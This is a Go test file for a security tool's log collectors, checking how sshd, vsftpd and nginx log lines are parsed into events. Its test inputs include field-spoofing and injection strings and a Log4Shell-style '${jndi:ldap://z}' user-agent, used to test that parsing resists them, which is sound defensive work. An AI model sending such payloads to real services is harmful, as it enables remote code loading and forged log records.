package collect

import (
	"testing"

	"github.com/1sec-project/1sec/internal/core"
	"github.com/rs/zerolog"
)

func TestSignInLinesNameTheRightPerson(t *testing.T) {
	c := NewAuthLogCollector("", "")
	const head = "Jan  1 03:12:09 web01 "
	const ftp = head + "vsftpd[88]: pam_unix(vsftpd:auth): authentication failure; logname= uid=0 euid=0 tty=ftp ruser="
	for line, want := range map[string][3]string{
		ftp + "mia rhost=203.0.113.1  user=mia":                                          {"auth_failure", "mia", "203.0.113.1"},
		ftp + "x rhost=198.51.100.9 rhost=203.0.113.1  user=mia":                         {"auth_failure", "", ""},
		"2027-01-01T03:12:09.1+00:00 web01 " + ftp[len(head):] + "mia rhost=203.0.113.1": {"auth_failure", "mia", "203.0.113.1"},
		// sshd writes its own line for these
		head + "sshd[9]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=203.0.113.1  user=root": {},
		head + "sshd[9]: PAM 2 more authentication failures; logname= uid=0 euid=0 tty=ssh ruser= rhost=203.0.113.1  user=root":          {},
		head + "sshd[9]: pam_unix(sshd:session): session opened for user root(uid=0) by (uid=0)":                                         {},
		head + "CRON[9]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)":                                         {},
		head + "sshd[9]: Failed password for root from 203.0.113.1 port 50022 ssh2":                                                      {"auth_failure", "root", "203.0.113.1"},
		head + "sshd[9]: Accepted keyboard-interactive/pam for mia from 203.0.113.1 port 50022 ssh2":                                     {"auth_success", "mia", "203.0.113.1"},
		head + "sshd[9]: error: PAM: Authentication failure for mia from 203.0.113.1":                                                    {"auth_failure", "mia", "203.0.113.1"},
		head + "sshd[9]: error: PAM: User not known to the underlying authentication module for illegal user mia from 203.0.113.1":       {"auth_failure", "mia", "203.0.113.1"},
		head + "sshd[9]: error: PAM: Authentication failure for illegal user x from 198.51.100.9 from 203.0.113.1":                       {"auth_failure", "x from 198.51.100.9", "203.0.113.1"},
	} {
		e := c.parseLine(line)
		if e == nil {
			if want[0] != "" {
				t.Errorf("not read: %s", line)
			}
			continue
		}
		user, _ := e.Details["username"].(string)
		if got := [3]string{e.Type, user, e.SourceIP}; got != want {
			t.Errorf("%s:\n got %q\nwant %q", line, got, want)
		}
	}
}

// The user name, the page and the program name in an access log come from the
// visitor. No request may hide itself or another field with them.
func TestAccessLogLinesWithOddFields(t *testing.T) {
	const tail = ` [01/Jan/2027:03:12:09 +0000] "GET /a?x=1 HTTP/1.1" 200 12 "-" "curl/8"`
	for line, want := range map[string][4]string{
		`203.0.113.1 - mia` + tail:                        {"203.0.113.1", "mia", "/a?x=1", "curl/8"},
		`203.0.113.1 - mia lee` + tail:                    {"203.0.113.1", "mia lee", "/a?x=1", "curl/8"},
		`203.0.113.1 - ` + tail:                           {"203.0.113.1", "", "/a?x=1", "curl/8"},
		`203.0.113.1 - a [b] \x22GET /x\x22 200 1` + tail: {"203.0.113.1", `a [b] \x22GET /x\x22 200 1`, "/a?x=1", "curl/8"},
		`203.0.113.1 - - [01/Jan/2027:03:12:09 +0000] "GET / HTTP/1.1" 200 12 "https://a.example/\"b" "x \"y\" ${jndi:ldap://z}"`: {"203.0.113.1", "", "/", `x \"y\" ${jndi:ldap://z}`},
	} {
		var got *core.SecurityEvent
		read := NewNginxCollector("", "").publish(line, func(e *core.SecurityEvent) error { got = e; return nil }, zerolog.Nop())
		if !read || got == nil {
			t.Errorf("not read: %s", line)
			continue
		}
		user, _ := got.Details["user_id"].(string)
		if have := [4]string{got.SourceIP, user, got.Details["path"].(string), got.UserAgent}; have != want {
			t.Errorf("%s:\n got %q\nwant %q", line, have, want)
		}
	}
}
